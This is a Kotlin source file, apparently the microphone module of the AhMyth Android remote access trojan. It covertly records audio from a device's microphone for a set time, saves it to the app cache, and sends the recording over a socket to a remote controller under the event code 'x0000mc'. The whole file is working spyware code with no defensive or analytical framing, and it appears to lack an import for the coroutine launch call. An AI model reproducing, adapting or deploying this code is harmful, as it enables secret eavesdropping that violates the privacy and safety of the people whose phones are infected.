package ahmyth.mine.king.ahmyth

import android.content.Context
import android.media.MediaRecorder
import android.util.Log
import org.json.JSONObject
import java.io.BufferedInputStream
import java.io.File
import java.io.FileInputStream
import java.util.Timer
import java.util.TimerTask
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers

object MicManager {

    private const val TAG = "MediaRecording"
    private var audioFile: File? = null
    private var recorder: MediaRecorder? = null
    private var stopRecordingTask: TimerTask? = null

    fun startRecording(seconds: Int) {
        CoroutineScope(Dispatchers.IO).launch {
            try {
                val context = MainService.getContextOfApplication() ?: return@launch
                val dir = context.cacheDir

                audioFile = File.createTempFile("sound", ".mp4", dir)
                Log.e("DIRR", dir.absolutePath)

                recorder = MediaRecorder().apply {
                    setAudioSource(MediaRecorder.AudioSource.MIC)
                    setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                    setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                    setOutputFile(audioFile!!.absolutePath)
                    prepare()
                    start()
                }

                stopRecordingTask = object : TimerTask() {
                    override fun run() {
                        stopRecording()
                    }
                }

                Timer().schedule(stopRecordingTask!!, seconds * 1000L.toLong())

            } catch (e: Exception) {
                Log.e(TAG, "Error starting recording", e)
            }
        }
    }

    private fun stopRecording() {
        try {
            recorder?.apply {
                stop()
                release()
            }
            recorder = null

            audioFile?.let { file ->
                sendVoice(file)
            }
        } catch (e: Exception) {
            Log.e(TAG, "Error stopping recording", e)
        }
    }

    private fun sendVoice(file: File) {
        CoroutineScope(Dispatchers.IO).launch {
            try {
                val size = file.length().toInt()
                val data = ByteArray(size)

                BufferedInputStream(FileInputStream(file)).use { buf ->
                    buf.read(data, 0, size)
                }

                val json = JSONObject()
                json.put("file", true)
                json.put("name", file.name)
                json.put("buffer", data)

                val socket = ConnectionManager.getSocket()
                socket?.emit("x0000mc", arrayOf(json))
            } catch (e: Exception) {
                Log.e(TAG, "Error sending voice", e)
            }
        }
    }
}